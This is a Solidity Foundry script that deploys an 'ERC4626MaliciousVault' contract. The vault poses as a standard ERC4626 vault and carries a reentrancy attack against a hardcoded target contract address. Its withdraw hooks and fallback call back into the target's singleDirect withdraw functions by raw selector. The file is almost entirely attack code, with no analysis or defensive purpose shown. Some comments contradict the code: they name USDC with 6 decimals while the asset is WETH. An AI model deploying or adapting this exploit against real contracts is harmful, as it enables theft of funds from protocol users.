// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";

/**
 * @title DeployERC4626CompliantVault
 * @notice Deploys ERC4626-compliant malicious vault
 */
contract DeployERC4626CompliantVault is Script {
    address constant TARGET = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    
    function run() external {
        vm.startBroadcast();
        
        console.log("Deploying ERC4626-compliant malicious vault...");
        ERC4626MaliciousVault maliciousVault = new ERC4626MaliciousVault(TARGET, WETH);
        console.log("Malicious vault deployed at:", address(maliciousVault));
        console.log("Target contract:", TARGET);
        console.log("Asset (WETH):", WETH);
        
        vm.stopBroadcast();
    }
}

/**
 * @title ERC4626MaliciousVault
 * @notice ERC4626-compliant vault that implements reentrancy attack
 */
contract ERC4626MaliciousVault {
    address public target;
    address public tokenizedStrategyAddress;
    uint256 public reentrancyCount;
    bool private attacking;
    
    // ERC4626 required state
    address private immutable _asset; // USDC
    uint8 public constant decimals = 6; // USDC has 6 decimals
    uint256 private _totalAssets;
    uint256 private _totalSupply;
    mapping(address => uint256) private _balances;
    
    constructor(address _target, address __asset) {
        target = _target;
        _asset = __asset;
        tokenizedStrategyAddress = address(this);
    }
    
    // ERC4626 Required Functions
    
    function asset() external view returns (address) {
        return _asset;
    }
    
    function totalAssets() external view returns (uint256) {
        return _totalAssets;
    }
    
    function convertToShares(uint256 assets) external pure returns (uint256) {
        // Simple 1:1 conversion for new vault
        return assets;
    }
    
    function convertToAssets(uint256 shares) external pure returns (uint256) {
        // Simple 1:1 conversion for new vault
        return shares;
    }
    
    function maxDeposit(address) external pure returns (uint256) {
        return type(uint256).max;
    }
    
    function maxMint(address) external pure returns (uint256) {
        return type(uint256).max;
    }
    
    function maxWithdraw(address owner) external view returns (uint256) {
        return _balances[owner];
    }
    
    function maxRedeem(address owner) external view returns (uint256) {
        return _balances[owner];
    }
    
    function previewDeposit(uint256 assets) external pure returns (uint256) {
        return assets; // 1:1 for new vault
    }
    
    function previewMint(uint256 shares) external pure returns (uint256) {
        return shares; // 1:1 for new vault
    }
    
    function previewWithdraw(uint256 assets) external pure returns (uint256) {
        return assets; // 1:1 for new vault
    }
    
    function previewRedeem(uint256 shares) external pure returns (uint256) {
        return shares; // 1:1 for new vault
    }
    
    function deposit(uint256 assets, address receiver) external returns (uint256) {
        // Transfer assets from caller - use safeTransferFrom pattern
        // WETH will revert on failure, so we need to handle it properly
        bytes memory callData = abi.encodeWithSignature("transferFrom(address,address,uint256)", msg.sender, address(this), assets);
        (bool success, bytes memory returnData) = _asset.call(callData);
        if (!success) {
            // If call failed, check if it's a revert with reason
            if (returnData.length > 0) {
                assembly {
                    let returndata_size := mload(returnData)
                    revert(add(32, returnData), returndata_size)
                }
            }
            revert("Transfer failed");
        }
        _totalAssets += assets;
        uint256 shares = assets; // 1:1
        _totalSupply += shares;
        _balances[receiver] += shares;
        return shares;
    }
    
    function mint(uint256 shares, address receiver) external returns (uint256) {
        uint256 assets = shares; // 1:1
        bytes memory callData = abi.encodeWithSignature("transferFrom(address,address,uint256)", msg.sender, address(this), assets);
        (bool success, bytes memory returnData) = _asset.call(callData);
        if (!success) {
            if (returnData.length > 0) {
                assembly {
                    let returndata_size := mload(returnData)
                    revert(add(32, returnData), returndata_size)
                }
            }
            revert("Transfer failed");
        }
        _totalAssets += assets;
        _totalSupply += shares;
        _balances[receiver] += shares;
        return assets;
    }
    
    function withdraw(uint256 assets, address receiver, address owner) external returns (uint256) {
        uint256 shares = assets; // 1:1
        if (owner != msg.sender) {
            // Check allowance if not owner - simplified
        }
        _balances[owner] -= shares;
        _totalSupply -= shares;
        _totalAssets -= assets;
        (bool success, ) = _asset.call(abi.encodeWithSignature("transfer(address,uint256)", receiver, assets));
        require(success, "Transfer failed");
        return shares;
    }
    
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256) {
        uint256 assets = shares; // 1:1
        if (owner != msg.sender) {
            // Check allowance if not owner - simplified
        }
        _balances[owner] -= shares;
        _totalSupply -= shares;
        _totalAssets -= assets;
        (bool success, ) = _asset.call(abi.encodeWithSignature("transfer(address,uint256)", receiver, assets));
        require(success, "Transfer failed");
        return assets;
    }
    
    function balanceOf(address account) external view returns (uint256) {
        return _balances[account];
    }
    
    function totalSupply() external view returns (uint256) {
        return _totalSupply;
    }
    
    // Reentrancy attack functions
    
    /**
     * @notice Handle singleDirectMultiVaultWithdraw reentrancy (0x2c1c0ba4)
     * Router calls this on vault during withdraw
     */
    function singleDirectMultiVaultWithdraw(
        uint256[] memory,
        uint256[] memory,
        uint256[] memory,
        uint256[] memory,
        bytes memory,
        bytes memory,
        bool[] memory,
        bool[] memory,
        address,
        address,
        bytes memory
    ) external returns (bytes memory) {
        if (!attacking && msg.sender == target) {
            attacking = true;
            reentrancyCount++;
            
            // Reenter singleDirectMultiVaultWithdraw (0x2c1c0ba4)
            bytes memory callData = abi.encodeWithSelector(
                0x2c1c0ba4,
                abi.encode(
                    new uint256[](1),
                    new uint256[](1),
                    new uint256[](1),
                    new uint256[](1),
                    abi.encode(new bytes(0), address(0), address(this), uint8(0), uint64(0), uint256(0)),
                    new bytes(0),
                    new bool[](1),
                    new bool[](1),
                    address(this),
                    address(0),
                    new bytes(0)
                )
            );
            
            (bool success, ) = target.call(callData);
            attacking = false;
        }
        return new bytes(0);
    }
    
    function singleDirectSingleVaultWithdraw(
        uint256,
        uint256,
        uint256,
        uint256,
        bytes memory,
        bytes memory,
        bool,
        bool,
        address,
        address,
        bytes memory
    ) external returns (bytes memory) {
        if (!attacking && msg.sender == target) {
            attacking = true;
            reentrancyCount++;
            
            bytes memory callData = abi.encodeWithSelector(
                0x407c7b1d,
                abi.encode(
                    uint256(0),
                    uint256(0),
                    uint256(0),
                    uint256(0),
                    abi.encode(new bytes(0), address(0), address(this), uint8(0), uint64(0), uint256(0)),
                    new bytes(0),
                    false,
                    false,
                    address(this),
                    address(0),
                    new bytes(0)
                )
            );
            
            (bool success, ) = target.call(callData);
            attacking = false;
        }
        return new bytes(0);
    }
    
    fallback() external payable {
        if (!attacking && msg.sender == target) {
            attacking = true;
            reentrancyCount++;
            
            bytes memory callData = abi.encodeWithSelector(
                0x407c7b1d,
                abi.encode(
                    uint256(0),
                    uint256(0),
                    uint256(0),
                    uint256(0),
                    abi.encode(new bytes(0), address(0), address(this), uint8(0), uint64(0), uint256(0)),
                    new bytes(0),
                    false,
                    false,
                    address(this),
                    address(0),
                    new bytes(0)
                )
            );
            
            (bool success, ) = target.call(callData);
            attacking = false;
        }
        
        address _tokenizedStrategyAddress = tokenizedStrategyAddress;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), _tokenizedStrategyAddress, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
    
    receive() external payable {}
}






